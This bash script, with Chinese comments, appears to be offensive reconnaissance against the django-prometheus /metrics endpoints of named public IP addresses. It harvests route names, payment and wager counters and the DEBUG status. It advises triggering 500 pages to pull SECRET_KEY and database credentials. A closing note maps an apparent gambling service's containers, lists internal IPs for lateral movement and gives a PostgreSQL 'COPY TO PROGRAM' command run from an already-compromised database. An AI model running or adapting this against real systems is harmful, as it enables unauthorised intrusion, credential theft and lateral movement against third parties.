#!/usr/bin/env bash
# django-prometheus /metrics 未鉴权泄露面取证
# 用法: bash django_prom_metrics_leak.sh 208.97.227.55 "9090 9091 9092"
set -u
IP="${1:?usage: $0 <ip> [ports]}"
PORTS="${2:-9090 9091 9092}"
OUT="./prom_${IP//./_}"; mkdir -p "$OUT"

for p in $PORTS; do
  echo "=== $p ==="
  curl -s --noproxy '*' -m 8 -D "$OUT/h_$p.txt" -o "$OUT/m_$p.txt" \
       -w "HTTP:%{http_code} SIZE:%{size_download}\n" "http://$IP:$p/"
  head -3 "$OUT/h_$p.txt"
  head -c 160 "$OUT/m_$p.txt"; echo
done

echo
echo "===== 应用元信息（debug / environment / version）====="
grep -ah '_app_info{' "$OUT"/m_*.txt | sort -u

echo
echo "===== 全部已注册 view 路由名 ====="
grep -aho 'view="[^"]*"' "$OUT"/m_*.txt | sort -u

echo
echo "===== 自研业务指标族（非 django/python/process）====="
grep -aho '^# HELP [a-z_]*' "$OUT"/m_*.txt | awk '{print $3}' | sort -u \
  | grep -viE '^(django|python|process|prometheus)'

echo
echo "===== 出货业务 counter 是否有样本（deposits/withdrawals/wagers/wins）====="
grep -ahE '^(deposits|withdrawals|wagers|wins)_total' "$OUT"/m_*.txt || echo "(仅 HELP/TYPE，无样本行 → 业务未触发)"

echo
echo "===== 判定 ====="
if grep -aq 'django_http_requests' "$OUT"/m_*.txt; then
  echo "[+] Django 应用指标未鉴权暴露，view 路由名单已泄露"
else
  echo "[-] 仅有 python/process 指标（纯 exporter 或未接 middleware），信息量低"
fi
if grep -aq 'debug="True"' "$OUT"/m_*.txt; then
  echo "[!] DEBUG=True —— Web 端口恢复后优先打 500 页取 settings(SECRET_KEY/DB)"
fi

# ---------------------------------------------------------------------------
# 【2026-11-09 追加 · task#61 / finding 592 · 208.97.227.92 同镜像 compose 宿主】
# 三个容器的 django-prometheus 端口一起 publish 到公网，匿名 GET /metrics 全 200：
#   :9090 -> celery_worker    (3899B，只有 python_gc/process/*_app_info，无 django_* 维度)
#   :9091 -> kafka_consumer   (3896B，同上)
#   :9092 -> websocket        (98025B，主面)
# 9092 独有指标族：
#   django_http_requests_total_by_view_method_total
#   django_http_responses_total_by_status_view_method_total
#   http_requests_by_endpoint_total
#   celery_tasks_total / kafka_consumer_lag / kafka_messages_total / deposits_total
#   monkeytilt_app_info
# 角色映射来自返回体差异（非端口号约定，换一套 compose 会变），落库前务必重算。
# 内网横向面：同 compose 网内容器 IP 直连同样 200（实测 172.18.0.7:9092 / .8:9090 / .10:9091）。
# 已攻陷同栈 PostgreSQL 时可在 db 容器内交叉验证：
#   psql -c "COPY (SELECT 1) TO PROGRAM 'busybox wget -qO- http://172.18.0.7:9092/metrics | head -c 200';"
# ---------------------------------------------------------------------------
